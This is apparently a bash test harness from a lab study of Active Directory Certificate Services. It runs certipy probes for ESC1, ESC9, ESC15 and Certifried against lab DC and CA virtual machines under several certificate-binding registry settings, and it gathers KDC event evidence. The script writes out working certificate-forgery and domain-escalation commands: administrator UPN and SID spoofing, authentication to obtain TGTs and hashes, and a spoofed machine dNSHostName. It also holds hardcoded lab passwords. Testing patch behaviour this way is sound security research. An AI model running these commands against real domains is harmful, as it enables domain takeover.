#!/usr/bin/env bash
# 2C-probe-branch.sh - run the Wave 2C behaviour probes against one branch.
#
# Usage: ./2C-probe-branch.sh <branch-tag>
# Example: ./2C-probe-branch.sh patched-0707
#
# Assumes DC01, CA01 and Kali are running at that branch. certipy runs on Kali
# over SSH; the DC-side registry and event reads run through guestcontrol.
#
# Probe states, in this order:
#   as-found    the value the branch actually carries (the lab toggle left
#               SCBE=2 on every esc-full branch)
#   default     SCBE and CMM deleted, KDC restarted: the patch level's real
#               default, with no lab override
#   SCBE=0, SCBE=1, SCBE=2   explicit values, CMM left deleted
#
# Certificates per branch:
#   user      User template as alice, no -sid: does the CA add the SID
#             security extension (1.3.6.1.4.1.311.25.2) by itself
#   esc1      ESC1-SAN, SAN UPN administrator@lab.local, no -sid
#   esc1sid   ESC1-SAN, SAN UPN administrator@lab.local, -sid <administrator SID>
#   esc9      ESC9-NoSecExt (no SID extension in the template)
#   esc15     ESC15-V1ESS with the Client Authentication OID 1.3.6.1.5.5.7.3.2
#   cf        Machine template as CF01$ after the dNSHostName change
#
# KDC events: System log plus the
# Microsoft-Windows-Kerberos-Key-Distribution-Center/Operational channel,
# enabling the channel first when it is disabled (2C-20b).
#
# Evidence goes to evidence/02-config/2C/<branch>/.
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh

BR="${1:?branch tag}"
EVID="/opt/adcs-lab/evidence/02-config/2C/${BR}"
KALI='kali@10.0.1.154'
ASKPASS=/tmp/adcs-lab/askpass.sh
ADMIN_SID="${ADMIN_SID:-S-1-5-21-1111111111-2222222222-3333333333-500}"
mkdir -p "$EVID"
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"

log() { printf '[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }

kali() {
    SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh \
        -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        -o ConnectTimeout=20 "$KALI" \
        "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; cd /tmp/2C/$BR; $1" 2>/dev/null
}

gc() {
    # retry on the known guest-agent wedge ("Error starting guest session
    # (current status is: starting)"): three tries with a settle pause
    local out
    for i in 1 2 3; do
        out=$("$VBM" guestcontrol "$DC01_NAME" run \
            --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
            --username "$ADMIN_USER" --password "$ADMIN_PASS" \
            --wait-stdout --wait-stderr --timeout "${1:-180000}" \
            -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "${@:2}" 2>&1 | tr -d '\r')
        if ! printf '%s' "$out" | grep -q 'Error starting guest session'; then
            printf '%s\n' "$out"; return 0
        fi
        sleep 30
    done
    printf '%s\n' "$out"
    return 1
}

pull_dc() {
    local f="$1"
    "$VBM" guestcontrol "$DC01_NAME" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\\lab\\export\\$f" "C:\\labdata\\VirtualBox VMs\\adcs-lab\\staging\\$f" >/dev/null 2>&1 \
        && cp "${LAB_BASE}/staging/$f" "$EVID/$f"
}

push_dc() {
    local f="$1"
    cp "ps/$f" "${LAB_BASE}/staging/$f"
    "$VBM" guestcontrol "$DC01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "${LAB_BASE_WIN}\\staging\\$f" "C:\\lab\\$f" >/dev/null 2>&1
}

set_scbe() {
    local v="$1"
    gc 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '$v' -Tag '$BR-scbe-$v'" | tail -4
    pull_dc "2C-scbe-$BR-scbe-$v.txt"
}

clear_mapping() {
    gc 120000 -Command "& 'C:\lab\2C-21-clear-mapping.ps1' -Tag '$BR-default'" | tail -4
    pull_dc "2C-clear-mapping-$BR-default.txt"
}

kdc() {
    local stage="$1"
    gc 240000 -Command "& 'C:\lab\2C-20b-kdc-events-full.ps1' -WindowMinutes 5 -Tag '$BR-$stage' -EnableChannel" | tail -3
    pull_dc "2C-kdc-$BR-$stage.txt"
}

kali_run() {
    local label="$1"; shift
    log "kali: $label"
    kali "timeout 180 $* > $label.txt 2>&1; echo RC=\$? >> $label.txt"
}

# SID security extension check: parse the DER for the OID 1.3.6.1.4.1.311.25.2
# (06 09 2b 06 01 04 01 82 37 19 02) and keep the openssl text view.
sid_check() {
    local n="$1"
    kali "certipy cert -pfx $n.pfx -nokey -out $n.pem > $n-pem.txt 2>&1; openssl x509 -in $n.pem -text -noout > $n-cert.txt 2>&1; openssl x509 -in $n.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -o '06092b0601040182371902' | head -1 > $n-sid-oid.txt; echo RC=\$? >> $n-sid-oid.txt"
}

# --- prepare Kali work dir and ensure the DC scripts are present ---
kali "mkdir -p /tmp/2C/$BR; rm -f /tmp/2C/$BR/*"
for f in 2C-20b-kdc-events-full.ps1 2C-21-clear-mapping.ps1 2C-22-set-scbe.ps1; do push_dc "$f"; done

REQ_COMMON="-ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11"
AUTH_COMMON="-dc-ip 10.0.0.10 -ns 10.0.0.10"

log "=== branch $BR: health and template state ==="
kali_run certipy-find certipy find -u alice@lab.local -p '"P@ssw0rd-alice"' $AUTH_COMMON -ldap-scheme ldap -stdout -vulnerable
gc 240000 -Command "certutil -config 'CA01.lab.local\LAB-CA01-CA' -ping; certutil -config 'CA01.lab.local\LAB-CA01-CA' -CATemplates | Select-Object -First 6" | tail -12 > "$EVID/${BR}-ca-health.txt"

log "=== branch $BR: issue the probe certificates ==="
kali_run user-req certipy req -u alice@lab.local -p '"P@ssw0rd-alice"' $REQ_COMMON -template User -out user
kali_run esc1-req certipy req -u alice@lab.local -p '"P@ssw0rd-alice"' $REQ_COMMON -template ESC1-SAN -upn administrator@lab.local -out esc1
kali_run esc1sid-req certipy req -u alice@lab.local -p '"P@ssw0rd-alice"' $REQ_COMMON -template ESC1-SAN -upn administrator@lab.local -sid "$ADMIN_SID" -out esc1sid
kali_run esc9-req certipy req -u alice@lab.local -p '"P@ssw0rd-alice"' $REQ_COMMON -template ESC9-NoSecExt -out esc9
kali_run esc15-req certipy req -u alice@lab.local -p '"P@ssw0rd-alice"' $REQ_COMMON -template ESC15-V1ESS -upn administrator@lab.local -application-policies 1.3.6.1.5.5.7.3.2 -out esc15

log "=== branch $BR: SID extension and EKU parsing ==="
for n in user esc1 esc1sid esc9 esc15; do sid_check "$n"; done

log "=== branch $BR: as-found state ==="
kdc asfound-state
kali_run esc1-auth-asfound certipy auth -pfx esc1.pfx $AUTH_COMMON
kali_run esc1sid-auth-asfound certipy auth -pfx esc1sid.pfx $AUTH_COMMON
kali_run esc9-auth-asfound certipy auth -pfx esc9.pfx $AUTH_COMMON
kdc auth-asfound

log "=== branch $BR: true default (SCBE and CMM deleted) ==="
clear_mapping
kali_run esc1-auth-default certipy auth -pfx esc1.pfx $AUTH_COMMON
kali_run esc1sid-auth-default certipy auth -pfx esc1sid.pfx $AUTH_COMMON
kali_run esc9-auth-default certipy auth -pfx esc9.pfx $AUTH_COMMON
kdc auth-default

for v in 0 1 2; do
    log "=== branch $BR: SCBE=$v ==="
    set_scbe "$v"
    kali_run "esc1-auth-$v" certipy auth -pfx esc1.pfx $AUTH_COMMON
    kali_run "esc1sid-auth-$v" certipy auth -pfx esc1sid.pfx $AUTH_COMMON
    kali_run "esc9-auth-$v" certipy auth -pfx esc9.pfx $AUTH_COMMON
    kdc "auth-$v"
done

# --- Certifried: dNSHostName change plus a Machine certificate ---
log "=== branch $BR: Certifried ==="
kali_run cf-create certipy account create -u alice@lab.local -p '"P@ssw0rd-alice"' -user '"CF01\$"' -pass '"FakePass123!"' $AUTH_COMMON
kali_run cf-update certipy account update -u alice@lab.local -p '"P@ssw0rd-alice"' -user '"CF01\$"' -dns dc01.lab.local $AUTH_COMMON
kali_run cf-req certipy req -u '"CF01\$"' -p '"FakePass123!"' $REQ_COMMON -template Machine -out cf
kali_run cf-auth certipy auth -pfx cf.pfx $AUTH_COMMON
kali_run cf-delete certipy account delete -u alice@lab.local -p '"P@ssw0rd-alice"' -user '"CF01\$"' $AUTH_COMMON

# --- pull everything from Kali ---
log "pulling Kali evidence"
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" \
    "cd /tmp/2C/$BR && tar czf - ." 2>/dev/null | tar xzf - -C "$EVID"

# --- short human summary ---
{
    echo "branch=$BR time=$(date '+%d/%m/%Y %H:%M:%S')"
    echo "--- as found ---"
    grep -aE 'StrongCertificateBindingEnforcement|CertificateMappingMethods' "$EVID/2C-kdc-$BR-asfound-state.txt" 2>/dev/null
    echo "--- operational channel ---"
    grep -aE 'channel_exists|channel_after' "$EVID/2C-kdc-$BR-asfound-state.txt" 2>/dev/null
    echo "--- default (deleted) ---"
    grep -aE 'after_scbe|after_cmm' "$EVID/2C-clear-mapping-$BR-default.txt" 2>/dev/null
    echo "--- SID security extension (1.3.6.1.4.1.311.25.2) per certificate ---"
    for n in user esc1 esc1sid esc9 esc15; do
        printf '%s: ' "$n"
        if [ -s "$EVID/$n-sid-oid.txt" ] && grep -q 06092b06 "$EVID/$n-sid-oid.txt"; then echo PRESENT; else echo ABSENT; fi
    done
    echo "--- issued EKUs (esc15) ---"
    grep -a -A2 -E 'Application Policies|Enhanced Key Usage' "$EVID/esc15-cert.txt" 2>/dev/null | head -8
    for f in esc1-auth-asfound esc1sid-auth-asfound esc9-auth-asfound \
             esc1-auth-default esc1sid-auth-default esc9-auth-default \
             esc1-auth-0 esc1sid-auth-0 esc9-auth-0 \
             esc1-auth-1 esc1sid-auth-1 esc9-auth-1 \
             esc1-auth-2 esc1sid-auth-2 esc9-auth-2 \
             cf-create cf-update cf-req cf-auth; do
        echo "--- $f ---"
        grep -aE 'Got TGT|Saving credential|NT hash|KDC_ERR|error|Error|Successfully|not permitted|denied|Adding|Updating|Request ID|Saved|mismatch|strong' "$EVID/$f.txt" 2>/dev/null | head -8
    done
    echo "--- KDC events summary ---"
    for p in "$EVID"/2C-kdc-"$BR"-*.txt; do
        printf '%s: ' "$(basename "$p")"
        grep -a -cE '^--- id=' "$p" 2>/dev/null || echo 0
    done
} > "$EVID/probe-summary.txt"

log "done: $EVID/probe-summary.txt"
